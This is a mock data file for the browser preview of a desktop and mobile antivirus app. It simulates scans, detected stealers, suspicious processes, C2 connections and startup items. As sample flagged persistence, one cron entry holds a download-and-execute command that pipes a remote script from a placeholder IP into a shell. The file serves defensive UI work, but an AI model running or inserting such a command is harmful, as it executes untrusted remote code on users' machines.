/**
 * Browser-only preview backend. Loaded exclusively in `vite dev` when the page is not running inside
 * Tauri, so the UI can be designed and reviewed in a normal browser. Never bundled into the app.
 */
import { IS_ANDROID } from "./platform";
import type {
  AgentStatus, Config, FileReport, HistoryEvent, NetworkReport, Overview, PersistenceView, PostureReport, PrivacyReport,
  ProcessInfo, QuarantineItem, ScanEvent, ScanProfile, ScanSummary, ShieldStatus, SignInfo, LookupView,
} from "./api";

const now = () => new Date().toISOString();
const ago = (min: number) => new Date(Date.now() - min * 60000).toISOString();
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const hex = (n: number) => Array.from({ length: n }, () => "0123456789abcdef"[Math.floor(Math.random() * 16)]).join("");

const APPLE: SignInfo = { status: "valid", signer: "Software Signing", team_id: null, is_platform: true, notarized: true };
const signed = (signer: string, team: string): SignInfo => ({ status: "valid", signer, team_id: team, is_platform: false, notarized: true });
const UNSIGNED: SignInfo = { status: "unsigned", is_platform: false, detail: "code object is not signed at all" };
const ADHOC: SignInfo = { status: "ad_hoc", is_platform: false, detail: "adhoc signature" };

let dataAlerts: import("./api").DataAlert[] = [
  { id: "d1", time: new Date(Date.now() - 4 * 60000).toISOString(), level: "danger", reason: "untrusted_upload", pid: 4812, name: "sysupdate", exe: "/Users/demo/Downloads/sysupdate",
    signer: null, sent_bytes: 38_400_000, received_bytes: 120_000, window_secs: 120, remotes: ["185.220.101.4:443"], suspended: false },
];
const config: Config = {
  watch_paths: ["/Users/demo/Downloads", "/Users/demo/Desktop", "/Users/demo/Documents"],
  auto_quarantine: false, notifications: true, watch_persistence: true, max_file_size_mb: 200, scan_archives: true,
  check_signatures: true, exclusions: ["/Users/demo/Developer/node_modules"], allowlist: [], virustotal_api_key: "",
  auto_update_lists: true, abusech_auth_key: "demo-key-123", online_lookup_on_scan: false, language: new URLSearchParams(location.search).get("lang") ?? "", theme: "system",
  ransomware_shield: false, protected_folders: ["/Users/demo/Documents", "/Users/demo/Pictures", "/Users/demo/Desktop"],
  ransomware_auto_suspend: true, scheduled_scan: "off", scheduled_hour: 12,
  data_shield: true, data_shield_trusted: [], data_shield_auto_suspend: true, scan_disk_images: true,
};

const agent: AgentStatus = {
  pid: 0, version: "0.2.0", started_at: "", heartbeat: "", watching: [], files_checked: 0, threats: 0, persistence_items: 0, running: false,
};
let serviceInstalled = false;
let disabledStartup: import("./api").DisabledItem[] = [];

const threatA: FileReport = {
  path: "/Users/demo/Downloads/FlashPlayerInstaller.dmg ⟶ Installer.app/Contents/MacOS/Installer",
  member: "Installer.app/Contents/MacOS/Installer", size: 1_843_112, sha256: "9f2c4e7a1b3d5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcd", md5: hex(32),
  kind: "macho", kind_label: "Mach-O executable", signature: UNSIGNED, downloaded_from: "http://get-flash-update.example/download",
  findings: [
    { engine: "hash", name: "MalwareBazaar: AMOS Stealer", description: "Hash matches a known Atomic macOS Stealer sample", score: 100 },
    { engine: "yara", name: "MacOS_Stealer_Strings", description: "Contains strings used to harvest Keychain and browser passwords", score: 60 },
    { engine: "heuristic", name: "Unsigned download", description: "Unsigned executable downloaded from the internet", score: 25 },
  ],
  score: 100, verdict: "malicious", scanned_at: now(),
};
const threatB: FileReport = {
  path: "/Users/demo/Downloads/invoice_2026.pdf.command", size: 2_311, sha256: "4ab1c2d3e4f5061728394a5b6c7d8e9f00112233445566778899aabbccddeeff", md5: hex(32),
  kind: "script", kind_label: "Shell script", signature: null, downloaded_from: "https://mail.example.com/attachment",
  findings: [
    { engine: "heuristic", name: "Double extension", description: "File name hides its real type behind “.pdf”", score: 35 },
    { engine: "heuristic", name: "Downloads & runs code", description: "Script pipes a remote download into a shell (curl | sh)", score: 30 },
  ],
  score: 65, verdict: "suspicious", scanned_at: now(),
};

let quarantine: QuarantineItem[] = [
  { id: "q1", original_path: "/Users/demo/Downloads/cracked-photoshop/patcher", sha256: "c0ffee" + hex(58), size: 412_904, detection: "OSX.Adload", quarantined_at: ago(60 * 26) },
];
const events: HistoryEvent[] = [
  { time: ago(5), kind: "agent_started", target: "", detail: "Watching 3 folders" },
  { time: ago(42), kind: "detected", target: "/Users/demo/Downloads/cracked-photoshop/patcher", detail: "OSX.Adload (score 100)" },
  { time: ago(41), kind: "quarantined", target: "/Users/demo/Downloads/cracked-photoshop/patcher", detail: "OSX.Adload" },
  { time: ago(60 * 5), kind: "persistence_new", target: "~/Library/LaunchAgents/com.updater.helper.plist", detail: "New LaunchAgent" },
  { time: ago(60 * 30), kind: "lookup", target: "4ab1c2d3…", detail: "VirusTotal 0/71" },
  { time: ago(60 * 50), kind: "baseline", target: "", detail: "142 startup items accepted" },
];
let scans: ScanSummary[] = [];
let lastScan: ScanSummary | null = {
  id: "s0", profile: { type: "quick" }, started_at: ago(60 * 24 * 3), finished_at: ago(60 * 24 * 3 - 2), duration_ms: 94_000,
  files_scanned: 18_422, files_skipped: 31, errors: 0, bytes: 9_400_000_000, cancelled: false, threats: [],
};
scans.push(lastScan);
let hashdbUpdated: string | null = ago(60 * 24 * 2);
let hashes = 48_210;
let incidents: ShieldStatus["incidents"] = [];
let cancelFlag = false;
let scanning = false;

function overview(): Overview {
  return {
    version: "0.2.0", protection: { ...agent }, service: { installed: serviceInstalled, location: "~/Library/LaunchAgents/com.spinehog.agent.plist" },
    rules: 355, rule_warnings: [], hashes, hashdb_updated: hashdbUpdated, quarantined: quarantine.length, last_scan: lastScan,
    recent: events.slice(0, 10), data_dir: "/Users/demo/Library/Application Support/com.spinehog.app", os: "macos",
    online_configured: !!(config.abusech_auth_key || config.virustotal_api_key),
    definitions: {
      builtin_rules: 22, user_rules: 0, ...(IS_ANDROID ? { xprotect_version: null, xprotect_rules: 0, total_rules: 22 } : { xprotect_version: "5287", xprotect_rules: 333, total_rules: 355 }),
      hashes, hashdb_updated: hashdbUpdated, auto_update: true,
    },
  };
}

function posture(): PostureReport {
  const S = "x-apple.systempreferences:com.apple.";
  const checks: PostureReport["checks"] = [
    { id: "sip", category: "system", status: "pass", severity: "critical", title: "System Integrity Protection is on", detail: "Core system files are protected from modification.", fix: "", evidence: "System Integrity Protection status: enabled." },
    { id: "gatekeeper", category: "system", status: "pass", severity: "high", title: "Gatekeeper is on", detail: "Only apps from the App Store and identified developers can open.", fix: "", settings_url: `${S}preference.security?Privacy`, evidence: "assessments enabled" },
    { id: "filevault", category: "system", status: "fail", severity: "high", title: "FileVault disk encryption is off", detail: "If this Mac is lost or stolen, anyone can read your files.", fix: "Open System Settings → Privacy & Security → FileVault and click “Turn On…”. Keep the recovery key somewhere safe.", settings_url: `${S}preference.security?FileVault`, evidence: "FileVault is Off." },
    { id: "firewall", category: "network", status: "warn", severity: "high", title: "Firewall is off", detail: "Incoming connections to apps on this Mac are not filtered.", fix: "Open System Settings → Network → Firewall and turn it on.", settings_url: `${S}Network-Settings.extension?Firewall`, evidence: "Firewall is disabled. (State = 0)" },
    { id: "remote_login", category: "network", status: "warn", severity: "high", title: "Remote Login (SSH) is on", detail: "Port 22 is open to the local network.", fix: "If you don't use SSH, turn off Remote Login in System Settings → General → Sharing.", settings_url: `${S}Sharing-Settings.extension`, evidence: "sshd listening on *:22" },
    { id: "file_sharing", category: "network", status: "pass", severity: "medium", title: "File Sharing is off", detail: "", fix: "" },
    { id: "auto_updates", category: "updates", status: "pass", severity: "medium", title: "Automatic updates are on", detail: "macOS checks for updates automatically.", fix: "" },
    { id: "xprotect", category: "updates", status: "pass", severity: "medium", title: "XProtect definitions are current", detail: "Version 5287, updated 2 days ago.", fix: "" },
    { id: "os_version", category: "updates", status: "warn", severity: "high", title: "A macOS security update is available", detail: "macOS 26.2.1 contains security fixes.", fix: "Install it from System Settings → General → Software Update.", settings_url: "x-apple.systempreferences:com.apple.Software-Update-Settings.extension" },
    { id: "screen_lock", category: "access", status: "pass", severity: "high", title: "Password required right after sleep", detail: "", fix: "" },
    { id: "auto_login", category: "access", status: "pass", severity: "high", title: "Automatic login is off", detail: "", fix: "" },
    { id: "guest_account", category: "access", status: "unknown", severity: "medium", title: "Guest account status unknown", detail: "Could not read the login window preferences.", fix: "" },
  ];
  return { score: 72, checks, os_name: "macOS", os_version: "26.2", checked_at: now() };
}

function network(): NetworkReport {
  return {
    wifi: { interface: "en0", ssid: "Cafe_Free_WiFi", security: "None (open)", secure: false, channel: "36 (5GHz, 80MHz)" },
    dns: [{ address: "192.168.1.1", provider: null, private: true }, { address: "1.1.1.1", provider: "Cloudflare", private: false }],
    gateway: "192.168.1.1", public_note: null,
    lan_devices: [
      { ip: "192.168.1.1", mac: "a4:2b:b0:11:22:33", interface: "en0", is_gateway: true },
      { ip: "192.168.1.23", mac: "3c:22:fb:aa:bb:cc", interface: "en0", is_gateway: false },
      { ip: "192.168.1.40", mac: "f0:18:98:12:34:56", interface: "en0", is_gateway: false },
    ],
    connections: [
      { pid: 812, process: "Safari", exe: "/Applications/Safari.app/Contents/MacOS/Safari", protocol: "tcp", local: "192.168.1.10:51234", remote: "17.253.144.10:443", remote_ip: "17.253.144.10", remote_port: 443, state: "ESTABLISHED", blocklisted: false, process_signed: true },
      { pid: 1290, process: "Slack", exe: "/Applications/Slack.app/Contents/MacOS/Slack", protocol: "tcp", local: "192.168.1.10:51300", remote: "52.10.1.1:443", remote_ip: "52.10.1.1", remote_port: 443, state: "ESTABLISHED", blocklisted: false, process_signed: true },
      { pid: 4242, process: "helperd", exe: "/Users/demo/Library/Application Support/.helper/helperd", protocol: "tcp", local: "192.168.1.10:51400", remote: "185.220.101.7:8443", remote_ip: "185.220.101.7", remote_port: 8443, state: "ESTABLISHED", blocklisted: true, process_signed: false },
      { pid: 990, process: "node", exe: "/usr/local/bin/node", protocol: "tcp", local: "127.0.0.1:3000", remote: "127.0.0.1:52011", remote_ip: "127.0.0.1", remote_port: 52011, state: "TIME_WAIT", blocklisted: false, process_signed: false },
    ],
    listeners: [
      { pid: 1, process: "launchd", protocol: "tcp", address: "*", port: 22, exposed: true },
      { pid: 990, process: "node", protocol: "tcp", address: "127.0.0.1", port: 3000, exposed: false },
      { pid: 655, process: "rapportd", protocol: "tcp", address: "*", port: 49152, exposed: true },
    ],
    findings: [
      { engine: "network", name: "Open Wi-Fi network", description: "“Cafe_Free_WiFi” has no encryption; others nearby can see unencrypted traffic.", score: 40 },
      { engine: "network", name: "Connection to known C2 server", description: "helperd (PID 4242) is talking to 185.220.101.7, listed on Feodo Tracker.", score: 90 },
    ],
    blocklist_size: 4, blocklist_weak: true, blocklist_updated: ago(60 * 20), checked_at: now(),
  };
}

const procs: ProcessInfo[] = [
  { pid: 1, ppid: 0, name: "launchd", exe: "/sbin/launchd", cmdline: "/sbin/launchd", user: "root", cpu: 0.1, memory_bytes: 21_000_000, started_at: ago(60 * 72), signature: APPLE, connections: 0, suspended: false, findings: [], score: 0, verdict: "clean" },
  { pid: 812, ppid: 1, name: "Safari", exe: "/Applications/Safari.app/Contents/MacOS/Safari", cmdline: "Safari", user: "demo", cpu: 6.4, memory_bytes: 812_000_000, started_at: ago(180), signature: APPLE, connections: 14, suspended: false, findings: [], score: 0, verdict: "clean" },
  { pid: 1290, ppid: 1, name: "Slack", exe: "/Applications/Slack.app/Contents/MacOS/Slack", cmdline: "Slack", user: "demo", cpu: 2.1, memory_bytes: 530_000_000, started_at: ago(300), signature: signed("Slack Technologies, Inc.", "BQR82RBBHL"), connections: 6, suspended: false, findings: [], score: 0, verdict: "clean" },
  { pid: 990, ppid: 700, name: "node", exe: "/usr/local/bin/node", cmdline: "node server.js", user: "demo", cpu: 12.8, memory_bytes: 140_000_000, started_at: ago(40), signature: ADHOC, connections: 2, suspended: false, findings: [], score: 5, verdict: "clean" },
  { pid: 4242, ppid: 1, name: "helperd", exe: "/Users/demo/Library/Application Support/.helper/helperd", cmdline: "helperd --daemon", user: "demo", cpu: 31.5, memory_bytes: 64_000_000, started_at: ago(12), signature: UNSIGNED, connections: 3, suspended: false,
    findings: [
      { engine: "process", name: "Runs from a hidden folder", description: "Executable lives in a hidden directory inside Application Support", score: 30 },
      { engine: "process", name: "Unsigned", description: "The program has no code signature", score: 20 },
      { engine: "network", name: "Talks to C2 server", description: "Connected to 185.220.101.7 (Feodo Tracker)", score: 60 },
    ], score: 95, verdict: "malicious" },
  { pid: 5120, ppid: 1, name: "mdworker_shared", exe: "/System/Library/Frameworks/CoreServices.framework/mdworker_shared", cmdline: "mdworker_shared", user: "demo", cpu: 0.4, memory_bytes: 12_000_000, started_at: ago(2), signature: APPLE, connections: 0, suspended: false, findings: [], score: 0, verdict: "clean" },
  { pid: 6011, ppid: 1, name: "Updater", exe: "/private/tmp/Updater", cmdline: "/private/tmp/Updater -q", user: "demo", cpu: 1.2, memory_bytes: 18_000_000, started_at: ago(30), signature: ADHOC, connections: 1, suspended: false,
    findings: [{ engine: "process", name: "Runs from a temporary folder", description: "Programs rarely run from /tmp", score: 35 }], score: 40, verdict: "suspicious" },
];

function privacy(): PrivacyReport {
  const e = (service: string, label: string, tcc: string, app: string, client: string, sig: SignInfo | null, risk: "clean" | "suspicious" | "malicious", note?: string): PrivacyReport["entries"][number] => ({
    service, tcc_service: tcc, service_label: label, client, app_name: app, app_path: `/Applications/${app}.app`, allowed: true, scope: "user",
    last_modified: ago(60 * 24 * Math.floor(Math.random() * 90)), signature: sig, risk, note: note ?? null,
  });
  return {
    readable: true, message: null, entries: [
      e("camera", "Camera", "kTCCServiceCamera", "zoom.us", "us.zoom.xos", signed("Zoom Video Communications, Inc.", "BJ4HAAB9B3"), "clean"),
      e("camera", "Camera", "kTCCServiceCamera", "FreeScreenRecorder", "com.free.recorder", UNSIGNED, "suspicious", "Unsigned app with camera access"),
      e("microphone", "Microphone", "kTCCServiceMicrophone", "zoom.us", "us.zoom.xos", signed("Zoom Video Communications, Inc.", "BJ4HAAB9B3"), "clean"),
      e("microphone", "Microphone", "kTCCServiceMicrophone", "Slack", "com.tinyspeck.slackmacgap", signed("Slack Technologies, Inc.", "BQR82RBBHL"), "clean"),
      e("screen_capture", "Screen Recording", "kTCCServiceScreenCapture", "FreeScreenRecorder", "com.free.recorder", UNSIGNED, "suspicious", "Can see everything on your screen"),
      e("accessibility", "Accessibility", "kTCCServiceAccessibility", "Rectangle", "com.knollsoft.Rectangle", signed("Ryan Hanson", "XSYZ3E4B7D"), "clean"),
      e("accessibility", "Accessibility", "kTCCServiceAccessibility", "helperd", "/Users/demo/Library/Application Support/.helper/helperd", UNSIGNED, "malicious", "Hidden background program can control your Mac"),
      e("full_disk_access", "Full Disk Access", "kTCCServiceSystemPolicyAllFiles", "Terminal", "com.apple.Terminal", APPLE, "clean"),
      e("full_disk_access", "Full Disk Access", "kTCCServiceSystemPolicyAllFiles", "Spinehog", "com.spinehog.app", signed("Spinehog", "SPINEHOG12"), "clean"),
    ],
  };
}

function startup(): PersistenceView {
  return {
    has_baseline: true, new_ids: ["la-helper"],
    items: [
      { id: "la-helper", kind: "LaunchAgent (user)", location: "/Users/demo/Library/LaunchAgents/com.updater.helper.plist", name: "com.updater.helper", command: "/Users/demo/Library/Application Support/.helper/helperd --daemon", target: "/Users/demo/Library/Application Support/.helper/helperd", target_exists: true, signature: UNSIGNED,
        findings: [{ engine: "persistence", name: "Hidden program", description: "Starts a program from a hidden folder", score: 40 }, { engine: "persistence", name: "Unsigned", description: "Target program is not signed", score: 25 }], score: 65, verdict: "suspicious" },
      { id: "li-slack", kind: "Login Item", location: "Background Task Management", name: "Slack", command: "/Applications/Slack.app", target: "/Applications/Slack.app", target_exists: true, signature: signed("Slack Technologies, Inc.", "BQR82RBBHL"), findings: [], score: 0, verdict: "clean" },
      { id: "ld-docker", kind: "LaunchDaemon", location: "/Library/LaunchDaemons/com.docker.vmnetd.plist", name: "com.docker.vmnetd", command: "/Library/PrivilegedHelperTools/com.docker.vmnetd", target: "/Library/PrivilegedHelperTools/com.docker.vmnetd", target_exists: true, signature: signed("Docker Inc", "9BNSXJN65R"), findings: [], score: 0, verdict: "clean" },
      { id: "cron-1", kind: "crontab", location: "crontab -l", name: "*/30 * * * *", command: "curl -s http://198.51.100.7/x | sh", target: null, target_exists: false, signature: null,
        findings: [{ engine: "persistence", name: "Download & execute", description: "Cron job pipes a remote download into a shell", score: 70 }], score: 70, verdict: "suspicious" },
    ],
  };
}

function shield(): ShieldStatus {
  return {
    enabled: config.ransomware_shield, auto_suspend: config.ransomware_auto_suspend,
    folders: config.protected_folders.map((p) => ({ path: p, exists: !p.includes("Missing"), canaries_ok: true })), incidents,
  };
}

/** The phone version of the demo data (`?os=android`). */
const SD = "/storage/emulated/0";
let access = false;
if (IS_ANDROID) {
  Object.assign(threatA, {
    path: "/data/app/~~Zk3==/com.fastclean.booster-1/base.apk", member: undefined, kind: "apk", kind_label: "Android app", signature: null, downloaded_from: null,
    app: { package: "com.fastclean.booster", label: "Fast Cleaner Pro" },
    findings: [{ engine: "hash", name: "MalwareBazaar: Anatsa", description: "Hash matches a known banking trojan", score: 100 }],
  } satisfies Partial<FileReport>);
  Object.assign(threatB, { path: `${SD}/Download/invoice_2026.pdf.apk`, kind: "apk", kind_label: "Android app", downloaded_from: null,
    findings: [{ engine: "heuristic", name: "Double extension", description: "File name hides its real type behind “.pdf”", score: 65 }] } satisfies Partial<FileReport>);
  quarantine[0].original_path = `${SD}/Download/free-coins.apk`;
  quarantine[0].detection = "Android.Joker";
  events.splice(0, events.length,
    { time: ago(42), kind: "detected", target: `${SD}/Download/free-coins.apk`, detail: "Android.Joker (score 100)" },
    { time: ago(41), kind: "quarantined", target: `${SD}/Download/free-coins.apk`, detail: "Android.Joker" });
}
function mockAndroid(cmd: string, args: Record<string, unknown>): unknown {
  const settings_url = "android-settings:SECURITY_SETTINGS";
  switch (cmd) {
    case "storage_access": return access;
    case "request_storage_access": access = true; window.dispatchEvent(new Event("focus")); return null;
    case "uninstall_app": case "dark_theme": case "leave_app": return null;
    case "app_installed": return false;
    case "window_insets": return { top: 24, right: 0, bottom: 16, left: 0 };
    case "list_folder": {
      const path = String(args.path ?? SD);
      const at = (name: string, size = 0) => ({ name, path: `${path}/${name}`, size });
      return path === SD
        ? { path, parent: null, folders: ["Android", "DCIM", "Documents", "Download", "Movies", "Music", "Pictures"].map((n) => at(n)), files: [at("notes.txt", 812)] }
        : { path, parent: path.slice(0, path.lastIndexOf("/")), folders: [], files: [at("invoice_2026.pdf.apk", 4_120_331), at("menu.pdf", 210_400)] };
    }
    case "get_overview": return { ...overview(), os: "android", data_dir: "/data/user/0/app.spinehog.mobile/files" };
    case "get_posture": return {
      score: 80, os_name: "Android", os_version: "17", checked_at: now(),
      checks: [
        { id: "screen_lock", category: "access", status: "pass", severity: "high", title: "Screen lock is on", detail: "", fix: "" },
        { id: "encryption", category: "system", status: "pass", severity: "high", title: "Storage is encrypted", detail: "", fix: "" },
        { id: "patch", category: "updates", status: "warn", severity: "high", title: "Security update is 5 months old", detail: "Known holes stay open until you install the newest update.", fix: "Open Settings, System, Software update.", settings_url },
        { id: "adb", category: "access", status: "warn", severity: "medium", title: "USB debugging is on", detail: "A computer connected by cable can control this phone.", fix: "Turn it off in Developer options.", settings_url },
      ],
    } satisfies PostureReport;
  }
  return undefined;
}

export async function mockInvoke(cmd: string, args: Record<string, unknown> = {}): Promise<unknown> {
  if (IS_ANDROID) {
    const r = mockAndroid(cmd, args);
    if (r !== undefined) return r;
  }
  await sleep(120 + Math.random() * 250);
  switch (cmd) {
    case "get_overview": return overview();
    case "cancel_scan": cancelFlag = true; return;
    case "is_scanning": return scanning;
    case "list_persistence": { await sleep(500); const v = startup(); return { ...v, items: v.items.filter((i) => !disabledStartup.some((d) => d.id === i.id)).map((i) => ({ ...i, can_disable: true })) }; }
    case "accept_persistence_baseline": return;
    case "list_disabled_startup": return [...disabledStartup];
    case "disable_startup": {
      const i = startup().items.find((x) => x.id === args.id);
      if (!i) throw "Startup item not found";
      disabledStartup.unshift({ id: i.id, kind_id: i.kind_id ?? "", name: i.name, location: i.location, command: i.command, time: now() });
      events.unshift({ time: now(), kind: "startup_disabled", target: i.name, detail: i.location });
      return;
    }
    case "enable_startup": disabledStartup = disabledStartup.filter((x) => x.id !== args.id); return;
    case "scan_single": return Math.random() > 0.5 ? { ...threatB, path: String(args.path) } : null;
    case "quarantine_file": {
      const item: QuarantineItem = { id: hex(8), original_path: String(args.path), sha256: hex(64), size: 120_000, detection: String(args.detection), quarantined_at: now() };
      quarantine.unshift(item);
      events.unshift({ time: now(), kind: "quarantined", target: item.original_path, detail: item.detection });
      return item;
    }
    case "list_quarantine": return [...quarantine];
    case "restore_quarantine": { const q = quarantine.find((x) => x.id === args.id); quarantine = quarantine.filter((x) => x.id !== args.id); return q?.original_path ?? ""; }
    case "delete_quarantine": quarantine = quarantine.filter((x) => x.id !== args.id); return;
    case "allow_file": config.allowlist.push(String(args.sha256)); return;
    case "lookup_hash": {
      await sleep(700);
      const v: LookupView = { sha256: String(args.target).length === 64 ? String(args.target) : threatA.sha256, errors: config.virustotal_api_key ? [] : ["VirusTotal: no API key configured"],
        results: [{ source: "MalwareBazaar", found: true, malicious: 1, suspicious: 0, total: 1, label: "AMOS Stealer", link: "https://bazaar.abuse.ch/" }] };
      return v;
    }
    case "get_config": return structuredClone(config);
    case "save_config": Object.assign(config, args.config as Config); return;
    case "update_db": await sleep(1200); hashes += 812; hashdbUpdated = now(); return "Added 812 new malware hashes (49,022 total)";
    case "import_hashes": return "Imported 120 hashes";
    case "history_events": return events.slice(0, Number(args.limit ?? 50));
    case "history_scans": return [...scans].reverse();
    case "start_protection":
      Object.assign(agent, { running: true, pid: 9001, started_at: now(), heartbeat: now(), watching: [...config.watch_paths], files_checked: 1284, persistence_items: 143 });
      events.unshift({ time: now(), kind: "agent_started", target: "", detail: "" });
      return null;
    case "stop_protection": agent.running = false; events.unshift({ time: now(), kind: "agent_stopped", target: "", detail: "" }); return;
    case "protection_status": if (agent.running) agent.files_checked += Math.floor(Math.random() * 20); return { ...agent };
    case "install_service": serviceInstalled = true; return { installed: true, location: "~/Library/LaunchAgents/com.spinehog.agent.plist" };
    case "uninstall_service": serviceInstalled = false; return;
    case "reveal_path": console.info("[mock] reveal", args.path); return;
    case "set_language": return args.lang;
    case "get_posture": await sleep(600); return posture();
    case "open_settings": console.info("[mock] open settings", args.url); return;
    case "get_privacy": await sleep(400); return privacy();
    case "revoke_permission": return;
    case "get_network": await sleep(700); return network();
    case "update_ip_blocklist": await sleep(800); return "C2 blocklist updated: 4 addresses";
    case "list_processes": await sleep(300); return procs.map((p) => ({ ...p, cpu: Math.max(0, p.cpu + (Math.random() - 0.5) * 3) }));
    case "process_action": {
      const p = procs.find((x) => x.pid === args.pid);
      if (!p) throw "Process not found";
      if (args.action === "kill") procs.splice(procs.indexOf(p), 1);
      else p.suspended = args.action === "suspend";
      return;
    }
    case "scan_process": { const p = procs.find((x) => x.pid === args.pid); return p && p.verdict !== "clean" ? { ...threatA, path: p.exe ?? p.name, findings: p.findings, score: p.score, verdict: p.verdict } : null; }
    case "ransomware_status": return shield();
    case "apply_ransomware_shield":
      if (config.ransomware_shield && !incidents.length && Math.random() > 0.6) {
        incidents = [{ id: "i1", time: ago(3), trigger: "burst", reason: "38 files were rewritten with unknown extensions in 4 seconds", folder: "/Users/demo/Documents",
          files: ["/Users/demo/Documents/report.docx.locked", "/Users/demo/Documents/budget.xlsx.locked"],
          suspects: [{ pid: 6011, name: "Updater", exe: "/private/tmp/Updater", written_bytes: 48_000_000, suspended: true }] }];
      }
      return shield();
    case "clear_incidents": incidents = []; return;
    case "data_alerts": return dataAlerts;
    case "clear_data_alerts": dataAlerts = []; return;
    case "trust_data_process": config.data_shield_trusted = [...config.data_shield_trusted, args.path as string]; dataAlerts = dataAlerts.filter((a) => a.exe !== args.path); return;
    case "shred": { const paths = args.paths as string[]; await sleep(900); return { files: paths.length, bytes: paths.length * 1_250_000, failed: [] }; }
    case "export_report": console.info("[mock] export report", args.path, String(args.content).length, "bytes"); return;
  }
  throw `mock: unknown command ${cmd}`;
}

export async function mockScan(profile: ScanProfile, onEvent: (e: ScanEvent) => void): Promise<ScanSummary> {
  if (scanning) throw "A scan is already running";
  scanning = true;
  cancelFlag = false;
  const total = profile.type === "full" ? 60 : profile.type === "quick" ? 30 : 15;
  const started = Date.now();
  const startedAt = now();
  const threats: FileReport[] = [];
  let files = 0, bytes = 0;
  const dirs = IS_ANDROID ? ["/storage/emulated/0/Download", "/storage/emulated/0/Android/media/com.whatsapp", "/data/app/com.maps.example"] : ["/Users/demo/Downloads", "/Users/demo/Desktop", "/Applications", "/Users/demo/Library/LaunchAgents", "/Users/demo/Documents"];
  for (let i = 0; i < total && !cancelFlag; i++) {
    await sleep(110);
    files += 180 + Math.floor(Math.random() * 300);
    bytes += 40_000_000 + Math.floor(Math.random() * 90_000_000);
    if (i === Math.floor(total * 0.4)) { threats.push(threatA); onEvent({ type: "threat", ...threatA }); }
    if (i === Math.floor(total * 0.7)) { threats.push(threatB); onEvent({ type: "threat", ...threatB }); }
    onEvent({ type: "progress", files_scanned: files, files_skipped: Math.floor(files / 400), threats: threats.length, bytes, current: `${dirs[i % dirs.length]}/file_${i}.bin`, elapsed_ms: Date.now() - started });
  }
  const s: ScanSummary = {
    id: hex(8), profile, started_at: startedAt, finished_at: now(), duration_ms: Date.now() - started, files_scanned: files,
    files_skipped: Math.floor(files / 400), errors: 1, bytes, cancelled: cancelFlag, threats, unchecked_total: 2,
    unchecked: IS_ANDROID ? [{ path: "/storage/emulated/0/Android/data", reason: "private_folder" }, { path: "/storage/emulated/0/Movies/holiday.mkv", reason: "large_file" }]
      : [{ path: "/Users/demo/Library/Mail", reason: "private_folder" }, { path: "/Users/demo/Downloads/backup.iso", reason: "large_file" }],
  };
  scanning = false;
  lastScan = s;
  scans.push(s);
  events.unshift({ time: now(), kind: "scan", target: profile.type, detail: `${files} files, ${threats.length} threats` });
  for (const t of threats) events.unshift({ time: now(), kind: "detected", target: t.path, detail: t.findings[0]?.name ?? "" });
  onEvent({ type: "done", ...s });
  return s;
}

export async function mockPick(directory: boolean): Promise<string[]> {
  await sleep(150);
  return directory ? ["/Users/demo/Projects"] : ["/Users/demo/Desktop/old-tax-return.pdf", "/Users/demo/Desktop/passport-scan.jpg"];
}
